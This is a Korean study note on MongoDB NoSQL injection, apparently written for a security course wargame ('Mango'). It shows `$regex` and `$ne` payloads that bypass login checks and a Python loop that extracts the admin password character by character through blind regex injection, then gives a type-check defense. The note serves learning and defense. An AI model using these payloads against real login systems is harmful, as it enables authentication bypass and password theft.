# NoSQL Injection (MongoDB)

> 한 줄 요약: 서버는 **문자열**이 올 줄 알았는데 **객체(연산자)**가 들어온다. SQLi와 뿌리가 같다: 입력이 데이터가 아니라 코드로 읽힌 것.

## 원리
- `upw[$regex]=.*`로 보내면 서버 안에서 `{"$regex": ".*"}`라는 객체가 된다 → DB가 명령으로 읽는다.
- `upw[$ne]=` → "비밀번호가 빈 값이 **아닌**" 조건 → 누구나 참 → 비밀번호 없이 통과

## 워게임: Mango (Blind)
플래그 = admin의 비밀번호. 응답은 참이면 아이디, 거짓이면 `undefined`.

| 요청 | 결과 | 이유 |
|---|---|---|
| `/login?uid=guest&upw[$regex]=.*` | guest | 무엇이든 맞음 = 참 |
| `/login?uid=guest&upw[$regex]=zzzz` | undefined | 거짓 |
| `/login?uid[$regex]=ad.in&upw[$regex]=D.{` | admin | `admin`, `dh` 필터를 `.`(아무 글자)로 우회 |

자동화 (강의 스크립트 구조):
```python
for i in range(32):            # 몇 번째 자리인지
    for ch in ALPHANUMERIC:    # 그 자리에 넣어 볼 글자
        r = requests.get(f'{HOST}/login?uid[$regex]=ad.in&upw[$regex]=D.{{{flag}{ch}')
        if r.text == 'admin':
            flag += ch
            break
```
참/거짓만 보고 한 글자씩 알아내는 것 = SQLi의 **Blind**와 같다.

## 방어
```js
if (typeof upw !== 'string') return res.send('잘못된 입력');   // 타입 검사
```
